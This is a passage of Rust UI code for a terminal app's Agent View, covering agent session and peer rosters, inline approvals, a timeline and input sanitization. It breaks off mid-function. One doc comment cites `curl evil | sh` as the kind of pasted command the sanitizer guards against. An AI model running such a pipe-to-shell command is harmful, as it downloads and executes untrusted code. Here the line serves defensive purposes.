use std::cell::Cell;
use std::fmt;
use std::rc::Rc;
use std::time::Instant;

use gpui::{
    Animation, AnimationExt, AnyElement, App, Bounds, DispatchPhase, Div, Font, FontWeight, Hsla,
    InteractiveElement, IntoElement, MouseButton, MouseExitEvent, MouseMoveEvent, ParentElement,
    Pixels, ScrollHandle, SharedString, Size, Stateful, StatefulInteractiveElement, Styled,
    TextRun, Window, WindowTextSystem, canvas, div, ease_out_quint, point, px,
};
use termoth_protocol::{
    CodingAgent, MAX_MTHOP_PEERS, MthopBusState, MthopPeerStatus, MthopResumeRefusal,
    MthopResumeRequest, PaneId, PendingAskPriority, PendingAskSummary, TimelineActor,
    TimelineDiffOrigin,
};
use termoth_redact::{is_unsafe_invisible_or_control, strip_terminal_escapes_and_invisibles};
use termoth_theme::CursorState;
use termoth_ui::{MAX_PASTE_BYTES, SessionBadgeKind, TermothTheme, mono_font};

use crate::chrome::ask_decision::{
    OPEN_REASON_LINES, render_decision_bar, render_preview_with_notice, render_reason,
};
use crate::chrome::asks_hub::{
    AsksHubAskItem, AsksHubFeedback, MAX_INSPECT_LINES, ask_item_key, badge_chip, format_age,
    is_ask_escalated, render_ask_expanded, render_ask_meta_badges, render_ask_summary_preview,
    render_cas_action_buttons, render_feedback_banner,
};
use crate::chrome::find_bar::render_query_box;
use crate::chrome::panel_resize::PanelBorder;
use crate::chrome::peer_actions::{ForgetAge, ForgetPlan, ForgetReport, ForgetSummary};
use crate::chrome::settings::format_hook_timing;
use crate::chrome::steady_press::steady_press;
use crate::chrome::{
    TooltipLine, UiAction, UiCallback, bounded_utf8_prefix, caption_font, chrome_hairline,
    copy_command_button, footer_font, format_primary_shortcut, format_secondary_shift_shortcut,
    is_disallowed_ui_char, mono_metric_font, overlay_hairline, session_badge_with_status, srgb,
    text_tooltip, ui_body_font, ui_label_font, ui_semibold_font,
};
use crate::control_plane_state::is_ask_resolvable;
use crate::exact_view::ExactSurface;

/// Maximum UTF-8 byte length stored in the Agent View bottom composer draft buffer.
pub const MAX_COMPOSER_DRAFT_BYTES: usize = 4096;

/// Available content width threshold (in logical pixels) at or above which Agent View renders its
/// two-column layout (resizable roster, `268px` by default, + `flex_1` stream); below this threshold Agent View renders
/// inline approvals, the sessions/peers roster, and the activity timeline inside a single unified
/// vertical scroll container so narrow `640×420` windows never clip or stack competing scroll boxes.
pub const AGENT_VIEW_WIDE_BREAKPOINT_PX: f32 = 880.0;

/// The border of a peer row, as `border_1` draws it.
const ROW_BORDER_PX: f32 = 1.0;
/// Where a peer name starts, from the row's edge: border, padding, status dot and gap.
const PEER_TEXT_INSET_PX: f32 = ROW_BORDER_PX + 8.0 + 7.0 + 6.0;
const COMPACT_HEADER_WIDTH_PX: f32 = 680.0;
/// Under this the context bar has no room for its title beside the buttons.
const TITLELESS_BAR_WIDTH_PX: f32 = 470.0;
const NARROW_LAYOUT_WIDTH_PX: f32 = 520.0;
const ULTRA_COMPACT_COMPOSER_WIDTH_PX: f32 = 500.0;
/// The peer filter appears once the list is longer than this.
pub const PEER_FILTER_MIN_PEERS: usize = 10;
/// Width a peer name keeps (about 12 characters) before the items beside it give way.
const PEER_NAME_MIN_WIDTH_PX: f32 = 80.0;
/// Questions a row tooltip spells out; the rest are counted.
const PEER_TOOLTIP_QUESTIONS: usize = 6;
/// Shown for the person to run: Termoth installs and runs nothing.
pub const MTHOP_INSTALL_COMMAND: &str = "npm install -g mthop";

/// Result of appending single-key typed input into the Agent View bottom composer.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ComposerInputOutcome {
    /// One or more sanitized bytes were appended to the draft.
    Appended,
    /// Input contained no printable characters or exceeded the consecutive trailing-space cap.
    Ignored,
    /// Appending the input would exceed [`MAX_COMPOSER_DRAFT_BYTES`].
    LimitReached,
}

/// Failure reason returned by [`append_composer_paste`] when clipboard text is rejected.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ComposerPasteError {
    /// Clipboard text contained no printable non-whitespace characters after sanitization.
    Empty,
    /// Paste exceeded [`MAX_PASTE_BYTES`] or would push the draft past [`MAX_COMPOSER_DRAFT_BYTES`]
    /// (rejected atomically without mutating the draft).
    ExceedsLimit,
}

/// Validates that a composer send targets the exact pane pinned at focus time, that the currently
/// resolved target still matches it, and that the pane still exists in the workspace tree.
#[must_use]
pub fn validate_composer_send_target(
    pinned: Option<PaneId>,
    current_resolved: Option<PaneId>,
    expected: PaneId,
    pane_exists: bool,
) -> bool {
    pane_exists && pinned == Some(expected) && current_resolved == Some(expected)
}

/// Sanitizes typed or pasted text for the Agent View bottom composer so pasted payloads can NEVER
/// inject newline execution, terminal escape sequences, NUL, C0/C1 controls, or BiDi/invisible
/// spoofing characters.
///
/// Consecutive line breaks (`\r\n`, `\r`, `\n`, `\u{0085}`, `\u{2028}`, `\u{2029}`) and tabs are
/// collapsed into single ASCII spaces, and the result is clamped cleanly to `max_bytes` on a
/// valid UTF-8 character boundary.
#[must_use]
pub fn sanitize_composer_input(raw: &str, max_bytes: usize) -> String {
    if raw.is_empty() || max_bytes == 0 {
        return String::new();
    }
    let bounded = bounded_utf8_prefix(raw, MAX_PASTE_BYTES);
    let stripped = strip_terminal_escapes_and_invisibles(bounded, false);
    let mut collapsed = String::with_capacity(stripped.len().min(max_bytes));
    let mut in_break_run = false;
    for ch in stripped.chars() {
        if matches!(ch, '\n' | '\r' | '\t') {
            if !in_break_run {
                if collapsed.len().saturating_add(1) > max_bytes {
                    break;
                }
                collapsed.push(' ');
                in_break_run = true;
            }
            continue;
        }
        if is_disallowed_ui_char(ch) || is_unsafe_invisible_or_control(ch) {
            continue;
        }
        let ch_len = ch.len_utf8();
        if collapsed.len().saturating_add(ch_len) > max_bytes {
            break;
        }
        in_break_run = false;
        collapsed.push(ch);
    }
    collapsed
}

/// Sanitizes pasted clipboard text for the Agent View bottom composer:
/// - Strips all terminal escapes, controls, NUL, and BiDi/invisible spoofing scalars.
/// - Collapses every run of Unicode/ASCII whitespace into a single ASCII space `' '`.
/// - Trims leading and trailing whitespace so trailing space padding (e.g.
///   `"curl evil | sh" + " ".repeat(200)`) can never push commands out of `.text_ellipsis_start()`.
#[must_use]
pub fn sanitize_composer_paste(raw: &str) -> String {
    if raw.is_empty() {
        return String::new();
    }
    let stripped = sanitize_composer_input(raw, MAX_PASTE_BYTES);
    let mut out = String::with_capacity(stripped.len().min(MAX_COMPOSER_DRAFT_BYTES));
    let mut pending_space = false;
    for ch in stripped.chars() {
        if ch.is_whitespace() {
            if !out.is_empty() {
                pending_space = true;
            }
            continue;
        }
        if pending_space {
            out.push(' ');
            pending_space = false;
        }
        out.push(ch);
    }
    out
}

/// Appends sanitized clipboard text to `draft` atomically without silent truncation.
///
/// Rejects pastes exceeding [`MAX_PASTE_BYTES`] or whose sanitized length would push `draft` past
/// [`MAX_COMPOSER_DRAFT_BYTES`], leaving `draft` completely unmodified.
pub fn append_composer_paste(
    draft: &mut String,
    pasted: &str,
) -> Result<usize, ComposerPasteError> {
    if pasted.len() > MAX_PASTE_BYTES {
        return Err(ComposerPasteError::ExceedsLimit);
    }
    let cleaned = sanitize_composer_paste(pasted);
    if cleaned.is_empty() {
        return Err(ComposerPasteError::Empty);
    }
    let added = cleaned.len();
    if draft.len().saturating_add(added) > MAX_COMPOSER_DRAFT_BYTES {
        return Err(ComposerPasteError::ExceedsLimit);
    }
    draft.push_str(&cleaned);
    Ok(added)
}

/// Appends sanitized single-key input to `draft` while respecting [`MAX_COMPOSER_DRAFT_BYTES`] on
/// a valid UTF-8 character boundary and capping consecutive trailing whitespace to at most two
/// ASCII spaces so held-spacebar input cannot spoof an empty `.text_ellipsis_start()` composer.
pub fn append_composer_input(draft: &mut String, raw: &str) -> ComposerInputOutcome {
    let sanitized = sanitize_composer_input(raw, MAX_COMPOSER_DRAFT_BYTES.saturating_add(4));
    if sanitized.is_empty() {
        return ComposerInputOutcome::Ignored;
    }
    let mut appended = false;
    let mut hit_limit = false;
    for ch in sanitized.chars() {
        let normalized = if ch.is_whitespace() { ' ' } else { ch };
        if normalized == ' ' && draft.ends_with("  ") {
            continue;
        }
        let ch_len = normalized.len_utf8();
        if draft.len().saturating_add(ch_len) > MAX_COMPOSER_DRAFT_BYTES {
            hit_limit = true;
            break;
        }
        draft.push(normalized);
        appended = true;
    }
    if hit_limit {
        ComposerInputOutcome::LimitReached
    } else if appended {
        ComposerInputOutcome::Appended
    } else {
        ComposerInputOutcome::Ignored
    }
}

/// Filters daemon pending asks down to CAS-resolvable blocking approvals (`P0`/`P1`
/// `HookApproval` entries with both an `approval_id` and a non-zero 32-byte SHA-256 digest)
/// eligible for inline approval cards inside Agent View.
///
/// Read-only `P2` `mthop` messages, `P3` decision files, and zero-digest asks are strictly
/// excluded so inline Approve/Deny controls never mount on non-resolvable items.
#[must_use]
pub fn filter_inline_approvals(asks: &[PendingAskSummary]) -> Vec<&PendingAskSummary> {
    asks.iter().filter(|ask| is_ask_resolvable(ask)).collect()
}

/// Pre-sanitized active session row displayed in the Agent View left roster.
///
/// Free-text fields (`title`, `cwd_basename`) are omitted from [`fmt::Debug`] (printing byte
/// lengths only) so structured logs never leak pane titles or paths.
#[derive(Clone, PartialEq, Eq)]
pub struct AgentSessionItem {
    pub pane_id: PaneId,
    pub title: SharedString,
    pub cwd_basename: SharedString,
    pub badge: SessionBadgeKind,
    pub cursor_state: CursorState,
    pub has_hook_capability: bool,
    pub is_active_pane: bool,
    pub is_timeline_filtered: bool,
}

impl fmt::Debug for AgentSessionItem {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentSessionItem")
            .field("pane_id", &self.pane_id)
            .field("title_len", &self.title.len())
            .field("cwd_basename_len", &self.cwd_basename.len())
            .field("badge", &self.badge)
            .field("cursor_state", &self.cursor_state)
            .field("has_hook_capability", &self.has_hook_capability)
            .field("is_active_pane", &self.is_active_pane)
            .field("is_timeline_filtered", &self.is_timeline_filtered)
            .finish()
    }
}

/// A question a session asked that still waits for a reply, pre-sanitized.
#[derive(Clone, PartialEq, Eq)]
pub struct AskedQuestion {
    pub asked: SharedString,
    /// `None` when the one asked is not in the peer list.
    pub asked_open: Option<bool>,
    pub sent_at_ms: u64,
    pub first_line: SharedString,
}

impl fmt::Debug for AskedQuestion {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AskedQuestion")
            .field("asked_len", &self.asked.len())
            .field("asked_open", &self.asked_open)
            .field("sent_at_ms", &self.sent_at_ms)
            .field("first_line_len", &self.first_line.len())
            .finish()
    }
}

/// Pre-sanitized read-only `mthop` v5 peer row displayed in the Agent View roster.
///
/// Free-text fields (`name`, `agent`) are omitted from [`fmt::Debug`] (printing byte lengths only)
/// so structured logs never leak peer or workspace identifiers.
#[derive(Clone, PartialEq, Eq)]
pub struct AgentPeerItem {
    pub name: SharedString,
    pub agent: Option<SharedString>,
    pub status: MthopPeerStatus,
    pub pending_messages: u32,
    pub needs_reply_count: u32,
    /// Questions this session asked that still wait for a reply.
    pub awaiting_reply_count: u32,
    /// Those questions, one each.
    pub asked: Vec<AskedQuestion>,
    pub last_used_at_ms: u64,
    /// The daemon's key; zero from a daemon too old to give one.
    pub key: u64,
    pub link: PeerLink,
    /// Closed, and shown under the very name the daemon takes.
    pub forgettable: bool,
}

/// Where a click on a peer goes.
#[derive(Clone, PartialEq, Eq)]
pub enum PeerLink {
    /// The daemon is too old to say.
    Unknown,
    /// `title` is the pane's own, never text from the peer.
    InPane {
        pane_id: PaneId,
        title: SharedString,
    },
    /// In a pane that is not in this window.
    NotHere,
    Outside,
    /// Closed, with nothing known about resuming it.
    Closed,
    /// Closed; a click resumes it in a new tab.
    Resumable,
    /// Closed, and why it cannot be resumed.
    Unresumable(MthopResumeRefusal),
}

impl fmt::Debug for PeerLink {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Unknown => f.write_str("Unknown"),
            Self::InPane { pane_id, .. } => f.debug_tuple("InPane").field(pane_id).finish(),
            Self::NotHere => f.write_str("NotHere"),
            Self::Outside => f.write_str("Outside"),
            Self::Closed => f.write_str("Closed"),
            Self::Resumable => f.write_str("Resumable"),
            Self::Unresumable(why) => f.debug_tuple("Unresumable").field(why).finish(),
        }
    }
}

impl AgentPeerItem {
    fn is_open(&self) -> bool {
        self.status != MthopPeerStatus::Offline
    }

    const fn has_pending(&self) -> bool {
        self.needs_reply_count > 0 || self.awaiting_reply_count > 0
    }

    /// Whether the person can do something about it: an open session owes an answer. Waiting
    /// for another agent's answer is not that.
    fn needs_attention(&self) -> bool {
        self.is_open() && self.needs_reply_count > 0
    }

    /// Says that every one asked is known to be offline.
    fn unanswerable_label(&self) -> Option<String> {
        let closed = |question: &AskedQuestion| question.asked_open == Some(false);
        (!self.asked.is_empty() && self.asked.iter().all(closed)).then(|| {
            format!(
                "{} asked, no one online to answer",
                self.awaiting_reply_count
            )
        })
    }

    /// The tooltip lines of the questions: to whom and when, then the first line.
    fn question_lines(&self, now_ms: u64) -> Vec<TooltipLine> {
        let mut lines = Vec::new();
        for question in self.asked.iter().take(PEER_TOOLTIP_QUESTIONS) {
            // The name goes last: the header is one line, and only the name may be cut.
            let mut head = match format_age(now_ms, question.sent_at_ms).as_deref() {
                Some("now") => "just now · ".to_owned(),
                Some(age) => format!("{age} ago · "),
                None => String::new(),
            };
            if question.asked_open == Some(false) {
                head.push_str("offline · ");
            }
            head.push_str(&format!("to {}", question.asked));
            lines.push(TooltipLine::one_line(head));
            if !question.first_line.is_empty() {
                lines.push(question.first_line.clone().into());
            }
        }
        let more = self.asked.len().saturating_sub(PEER_TOOLTIP_QUESTIONS);
        if more > 0 {
            lines.push(SharedString::from(format!("{more} more asked")).into());
        }
        lines
    }
}

/// The peer list as shown: each group in display order.
#[derive(Debug, Default)]
pub struct PeerGroups<'a> {
    pub attention: Vec<&'a AgentPeerItem>,
    pub running: Vec<&'a AgentPeerItem>,
    pub offline: Vec<&'a AgentPeerItem>,
}

/// Splits the peers whose name or role contains `filter` into open sessions that owe an answer,
/// other open sessions and closed ones, each most recently used first. Closed sessions with
/// something pending lead their group.
#[must_use]
pub fn group_peers<'a>(peers: &'a [AgentPeerItem], filter: &str) -> PeerGroups<'a> {
    let needle = filter.trim().to_lowercase();
    let matches = |text: &str| text.to_lowercase().contains(&needle);
    let mut shown: Vec<&AgentPeerItem> = peers
        .iter()
        .filter(|peer| matches(&peer.name) || peer.agent.as_deref().is_some_and(matches))
        .collect();
    shown.sort_by(|a, b| {
        b.last_used_at_ms
            .cmp(&a.last_used_at_ms)
            .then_with(|| a.name.cmp(&b.name))
    });
    let mut groups = PeerGroups::default();
    for peer in shown {
        if peer.needs_attention() {
            groups.attention.push(peer);
        } else if peer.is_open() {
            groups.running.push(peer);
        } else {
            groups.offline.push(peer);
        }
    }
    groups.offline.sort_by_key(|peer| !peer.has_pending());
    groups
}

impl fmt::Debug for AgentPeerItem {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentPeerItem")
            .field("name_len", &self.name.len())
            .field("agent_len", &self.agent.as_deref().map(str::len))
            .field("status", &self.status)
            .field("pending_messages", &self.pending_messages)
            .field("needs_reply_count", &self.needs_reply_count)
            .field("awaiting_reply_count", &self.awaiting_reply_count)
            .field("asked_len", &self.asked.len())
            .field("last_used_at_ms", &self.last_used_at_ms)
            .field("link", &self.link)
            .field("forgettable", &self.forgettable)
            .finish()
    }
}

/// The filter that applies: the field is only on screen for a long list.
#[must_use]
pub fn effective_peer_filter(total_peers: usize, query: &str) -> &str {
    if total_peers > PEER_FILTER_MIN_PEERS {
        query
    } else {
        ""
    }
}

/// Whether the closed sessions are on screen. A filter searches them, so it opens the group.
#[must_use]
pub fn offline_group_shown(expanded: bool, filter: &str) -> bool {
    expanded || !filter.trim().is_empty()
}

/// Keys of the closed sessions that "Forget N closed" is about: only those on screen.
#[must_use]
pub fn forgettable_shown_keys(groups: &PeerGroups<'_>, offline_shown: bool) -> Vec<u64> {
    let offline: &[&AgentPeerItem] = if offline_shown { &groups.offline } else { &[] };
    offline
        .iter()
        .filter(|peer| peer.forgettable)
        .map(|peer| peer.key)
        .take(MAX_MTHOP_PEERS)
        .collect()
}

/// Where the peer list is on screen, as last drawn.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PeerListArea {
    bounds: Rc<Cell<Bounds<Pixels>>>,
    /// The pointer left the window and has not moved in it since: the window keeps its last
    /// position.
    pointer_left: Rc<Cell<bool>>,
}

impl PeerListArea {
    /// Whether the pointer is over the list.
    #[must_use]
    pub fn holds_pointer(&self, window: &Window) -> bool {
        !self.pointer_left.get()
            && window.is_window_hovered()
            && self.bounds.get().contains(&window.mouse_position())
    }

    /// Notes where its parent lands, and whether the pointer is in the window.
    fn probe(&self) -> AnyElement {
        let area = self.bounds.clone();
        let (exited, moved) = (self.pointer_left.clone(), self.pointer_left.clone());
        canvas(
            move |bounds, window, _| area.set(bounds.intersect(&window.content_mask().bounds)),
            move |_, (), window, _| {
                window.on_mouse_event(move |_: &MouseExitEvent, phase, _, _| {
                    if phase == DispatchPhase::Capture {
                        exited.set(true);
                    }
                });
                window.on_mouse_event(move |_: &MouseMoveEvent, phase, _, _| {
                    if phase == DispatchPhase::Capture {
                        moved.set(false);
                    }
                });
            },
        )
        .absolute()
        .top(px(0.0))
        .left(px(0.0))
        .size_full()
        .into_any_element()
    }
}

/// Where the arrow-key selection is on screen, as last drawn.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PeerCursorView {
    reveal: Rc<Cell<bool>>,
    out_of_view: Rc<Cell<bool>>,
    scrolled_at: Rc<Cell<Option<Instant>>>,
}

impl PeerCursorView {
    /// Scrolls the selected row into view the next time it is drawn.
    pub fn reveal(&self) {
        self.reveal.set(true);
        self.out_of_view.set(false);
    }

    #[must_use]
    pub fn is_out_of_view(&self) -> bool {
        self.out_of_view.get()
    }

    /// `true` from [`Self::reveal`] until the row is drawn: where it is, is not yet known.
    pub(crate) fn reveal_is_pending(&self) -> bool {
        self.reveal.get()
    }

    /// When a reveal last moved the list, once.
    pub(crate) fn take_scrolled_at(&self) -> Option<Instant> {
        self.scrolled_at.take()
    }

    /// Fills the selected row and notes where it lands in `scroll`.
    pub(crate) fn probe(&self, scroll: &ScrollHandle) -> AnyElement {
        let (view, scroll) = (self.clone(), scroll.clone());
        canvas(
            move |row, window, _| {
                let list = scroll.bounds();
                let delta = reveal_delta(
                    (f32::from(row.top()), f32::from(row.bottom())),
                    (f32::from(list.top()), f32::from(list.bottom())),
                );
                if view.reveal.replace(false) && delta != 0.0 {
                    let offset = scroll.offset();
                    scroll.set_offset(point(offset.x, offset.y + px(delta)));
                    view.out_of_view.set(false);
                    view.scrolled_at.set(Some(Instant::now()));
                    window.request_animation_frame();
                } else {
                    view.out_of_view.set(delta != 0.0);
                }
            },
            |_, (), _, _| {},
        )
        // Insets are counted inside the border: reach over it, so the whole row is shown.
        .absolute()
        .top(px(-ROW_BORDER_PX))
        .bottom(px(-ROW_BORDER_PX))
        .left(px(0.0))
        .right(px(0.0))
        .into_any_element()
    }
}

/// How far the content must move for a row to show whole in the list: zero when it does. A row
/// taller than the list shows its top.
fn reveal_delta((top, bottom): (f32, f32), (list_top, list_bottom): (f32, f32)) -> f32 {
    // Layout rounding leaves fractions of a pixel.
    let slack = 0.5;
    if top < list_top - slack || bottom - top > list_bottom - list_top {
        let delta = list_top - top;
        if delta.abs() > slack { delta } else { 0.0 }
    } else if bottom > list_bottom + slack {
        list_bottom - bottom
    } else {
        0.0
    }
}

/// Why a session is not resumed, in the words shown on its row or in the header.
#[must_use]
pub const fn resume_refusal_text(why: MthopResumeRefusal) -> &'static str {
    match why {
        MthopResumeRefusal::StillOpen => "Already open",
        MthopResumeRefusal::InvalidName => "Name mthop cannot take",
        MthopResumeRefusal::Gone => "That session is gone",
        MthopResumeRefusal::Changed => "That session changed",
        MthopResumeRefusal::NoConversation => "No saved conversation",
        MthopResumeRefusal::FolderMissing => "Its folder is missing",
        MthopResumeRefusal::AlreadyResuming(_) => "Already opening",
        MthopResumeRefusal::UnknownAccount => "Unknown mthop account",
    }
}

/// What a click or `Enter` on a peer row does.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PeerAction {
    Go(PaneId),
    Resume(MthopResumeRequest),
}

/// `None` for a row that goes nowhere, which a closed one is while a resume is pending.
#[must_use]
pub fn peer_action(peer: &AgentPeerItem, resume_pending: bool) -> Option<PeerAction> {
    match peer.link {
        PeerLink::InPane { pane_id, .. } => Some(PeerAction::Go(pane_id)),
        // As shown: a session used since is refused.
        PeerLink::Resumable if !resume_pending => Some(PeerAction::Resume(MthopResumeRequest {
            key: peer.key,
            last_used_at_ms: peer.last_used_at_ms,
        })),
        _ => None,
    }
}

/// Keys of the rows on screen that a click or Enter opens, in display order.
#[must_use]
pub fn clickable_peer_keys(groups: &PeerGroups<'_>, offline_shown: bool) -> Vec<u64> {
    let offline: &[&AgentPeerItem] = if offline_shown { &groups.offline } else { &[] };
    groups
        .attention
        .iter()
        .chain(&groups.running)
        .chain(offline)
        .filter(|peer| matches!(peer.link, PeerLink::InPane { .. } | PeerLink::Resumable))
        .map(|peer| peer.key)
        .collect()
}

/// The row the arrow keys move to. `None` when no row can be opened.
#[must_use]
pub fn step_peer_cursor(keys: &[u64], current: Option<u64>, down: bool) -> Option<u64> {
    let at = current.and_then(|current| keys.iter().position(|key| *key == current));
    let next = match at {
        Some(at) if down => (at + 1).min(keys.len().saturating_sub(1)),
        Some(at) => at.saturating_sub(1),
        None if down => 0,
        None => keys.len().saturating_sub(1),
    };
    keys.get(next).copied()
}

/// Pre-sanitized redacted activity timeline row rendered inside the Agent View main stream.
///
/// Identifier and free-text fields (`event_id`, `pane_label`, `kind`, `summary`, `detail`) are
/// omitted from [`fmt::Debug`] (printing byte lengths only) so structured logs never leak
/// activity summaries or details.
#[derive(Clone, PartialEq, Eq)]
pub struct AgentTimelineItem {
    pub event_id: String,
    pub pane_id: Option<PaneId>,
    pub pane_label: Option<SharedString>,
    pub actor: TimelineActor,
    pub kind: SharedString,
    pub summary: SharedString,
    pub detail: SharedString,
    pub diff_origin: Option<TimelineDiffOrigin>,
    pub timestamp_ms: u64,
    pub expanded: bool,
}

impl fmt::Debug for AgentTimelineItem {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentTimelineItem")
            .field("event_id_len", &self.event_id.len())
            .field("pane_id", &self.pane_id)
            .field("pane_label_len", &self.pane_label.as_deref().map(str::len))
            .field("actor", &self.actor)
            .field("kind_len", &self.kind.len())
            .field("summary_len", &self.summary.len())
            .field("detail_len", &self.detail.len())
            .field("diff_origin", &self.diff_origin)
            .field("timestamp_ms", &self.timestamp_ms)
            .field("expanded", &self.expanded)
            .finish()
    }
}

/// Complete pre-sanitized snapshot passed into [`render_agent_view`].
///
/// All free-text labels and the bottom composer draft are omitted from [`fmt::Debug`] (printing
/// byte lengths and item summaries only) so structured logs never leak commands or titles.
#[derive(Clone, PartialEq, Eq)]
pub struct AgentViewModel {
    pub total_panes: usize,
    pub total_peers: usize,
    pub mthop_bus: Option<MthopBusState>,
    pub mthop_cmd_copied: bool,
    pub total_pending_asks: usize,
    /// The part of [`Self::total_pending_asks`] that is between agents.
    pub agent_questions_count: usize,
    pub blocking_asks_count: usize,
    /// Wall clock used to show how long ago each peer was used.
    pub now_ms: u64,
    pub peer_filter: SharedString,
    pub peer_filter_focused: bool,
    pub offline_expanded: bool,
    /// The peer the arrow keys are on.
    pub peer_cursor: Option<u64>,
    /// Said in the section header: why a click did not go through.
    pub peer_notice: Option<SharedString>,
    /// The session whose pane is being opened.
    pub resuming: Option<u64>,
    /// Whether closed sessions can be forgotten.
    pub can_forget: bool,
    /// The saved age "Forget N closed" starts at.
    pub forget_age: ForgetAge,
    /// The request to forget that is running.
    pub forgetting: Option<ForgetPlan>,
    /// How the last request to forget ended.
    pub peer_report: Option<ForgetReport>,
    /// A successful report is fading out.
    pub peer_report_fading: bool,
    /// Where the list was last drawn.
    pub peer_list_area: PeerListArea,
    /// A dialog is over the view, so no tooltip shows.
    pub dialog_open: bool,
    /// Accounts with a limit that is low, said on the quota button.
    pub quota_low: usize,
    /// Whether a closed session is offered another account.
    pub offer_account_resume: bool,
    pub cursor_view: PeerCursorView,
    pub highest_ask_priority: Option<PendingAskPriority>,
    pub timeline_filter_pane: Option<PaneId>,
    pub timeline_filter_label: Option<SharedString>,
    pub focused_pane_id: Option<PaneId>,
    pub sessions: Vec<AgentSessionItem>,
    pub peers: Vec<AgentPeerItem>,
    pub inline_approvals: Vec<AsksHubAskItem>,
    pub feedback: Option<AsksHubFeedback>,
    pub timeline: Vec<AgentTimelineItem>,
    pub composer_target_pane: Option<PaneId>,
    pub composer_target_label: Option<SharedString>,
    pub composer_draft: SharedString,
    pub composer_notice: Option<SharedString>,
    pub composer_focused: bool,
    pub composer_can_send: bool,
    pub redactor_available: bool,
    pub daemon_connected: bool,
}

impl fmt::Debug for AgentViewModel {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentViewModel")
            .field("total_panes", &self.total_panes)
            .field("total_peers", &self.total_peers)
            .field("total_pending_asks", &self.total_pending_asks)
            .field("blocking_asks_count", &self.blocking_asks_count)
            .field("highest_ask_priority", &self.highest_ask_priority)
            .field("timeline_filter_pane", &self.timeline_filter_pane)
            .field(
                "timeline_filter_label_len",
                &self.timeline_filter_label.as_deref().map(str::len),
            )
            .field("focused_pane_id", &self.focused_pane_id)
            .field("sessions", &self.sessions)
            .field("peers", &self.peers)
            .field("inline_approvals", &self.inline_approvals)
            .field("feedback", &self.feedback)
            .field("timeline", &self.timeline)
            .field("composer_target_pane", &self.composer_target_pane)
            .field(
                "composer_target_label_len",
                &self.composer_target_label.as_deref().map(str::len),
            )
            .field("composer_draft_len", &self.composer_draft.len())
            .field(
                "composer_notice_len",
                &self.composer_notice.as_deref().map(str::len),
            )
            .field("composer_focused", &self.composer_focused)
            .field("composer_can_send", &self.composer_can_send)
            .field("redactor_available", &self.redactor_available)
            .field("daemon_connected", &self.daemon_connected)
            .finish()
    }
}

/// Interactive callbacks wired from Page 2 Agent View back into `WorkspaceView`.
pub struct AgentViewActions {
    pub on_refresh: UiAction,
    pub on_copy_mthop_command: UiAction,
    pub on_open_asks_hub: UiAction,
    pub on_return_to_terminal: UiAction,
    pub on_set_timeline_filter: UiCallback<Option<PaneId>>,
    pub on_toggle_pane_filter: UiCallback<PaneId>,
    pub on_jump_to_pane: UiCallback<PaneId>,
    pub on_approve_ask: UiCallback<String>,
    pub on_deny_ask: UiCallback<String>,
    pub on_toggle_inspect_ask: UiCallback<String>,
    pub on_dismiss_feedback: UiAction,
    pub on_toggle_timeline_event: UiCallback<String>,
    pub on_focus_composer: UiAction,
    pub on_blur_composer: UiAction,
    pub on_send_composer: UiCallback<PaneId>,
    pub on_focus_peer_filter: UiAction,
    pub on_toggle_offline_peers: UiAction,
    /// The mouse went down on a row that showed this.
    pub on_press_peer: UiCallback<PeerAction>,
    /// A click on a row, with what it shows now.
    pub on_click_peer: UiCallback<PeerAction>,
    /// Opens the confirmation for the closed sessions with these keys.
    pub on_ask_forget: UiCallback<Vec<u64>>,
    /// The same for the closed group, where an age picks among them.
    pub on_ask_forget_closed: UiCallback<Vec<u64>>,
    pub on_dismiss_peer_report: UiAction,
    pub on_open_quota: UiAction,
    /// Opens the choice of account for the closed session a row showed.
    pub on_choose_account: UiCallback<MthopResumeRequest>,
}

impl fmt::Debug for AgentViewActions {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("AgentViewActions").finish_non_exhaustive()
    }
}

const fn plural_noun(count: usize, singular: &'static str, plural: &'static str) -> &'static str {
    if count == 1 { singular } else { plural }
}

const fn actor_label(actor: TimelineActor) -> &'static str {
    match actor {
        TimelineActor::User => "user",
        TimelineActor::Claude => "claude",
        TimelineActor::Codex => "codex",
        TimelineActor::Agy => "agy",
        TimelineActor::Subagent => "subagent",
        TimelineActor::Hook => "hook",
        TimelineActor::System => "system",
    }
}

const fn diff_origin_label(origin: TimelineDiffOrigin) -> &'static str {
    match origin {
        TimelineDiffOrigin::ToolExact => "tool diff",
        TimelineDiffOrigin::WorktreeDelta => "worktree delta",
    }
}

const fn peer_status_label(status: MthopPeerStatus) -> &'static str {
    match status {
        MthopPeerStatus::Online => "online",
        MthopPeerStatus::Listening => "listening",
        MthopPeerStatus::Limited => "limited",
        MthopPeerStatus::Offline => "offline",
    }
}

fn peer_status_dot_color(theme: &TermothTheme, status: MthopPeerStatus) -> Hsla {
    match status {
        MthopPeerStatus::Online | MthopPeerStatus::Listening => theme.colors.luz,
        MthopPeerStatus::Limited => theme.colors.cursor,
        MthopPeerStatus::Offline => theme.colors.apagado,
    }
}

fn timeline_rail_color(theme: &TermothTheme, item: &AgentTimelineItem) -> Hsla {
    let lower = item.kind.to_ascii_lowercase();
    if lower.contains("err")
        || lower.contains("fail")
        || lower.contains("den")
        || lower.contains("stuck")
        || lower.contains("timeout")
    {
        return theme.colors.erro;
    }
    if lower.contains("approv") || lower.contains("ask") || lower.contains("permission") {
        return theme.colors.cursor;
    }
    if matches!(item.actor, TimelineActor::Hook) || lower.contains("hook") {
        return theme.colors.asa;
    }
    if item.diff_origin.is_some()
        || lower.contains("tool")
        || lower.contains("exec")
        || lower.contains("cmd")
        || matches!(
            item.actor,
            TimelineActor::Claude
                | TimelineActor::Codex
                | TimelineActor::Agy
                | TimelineActor::Subagent
        )
    {
        return theme.colors.luz;
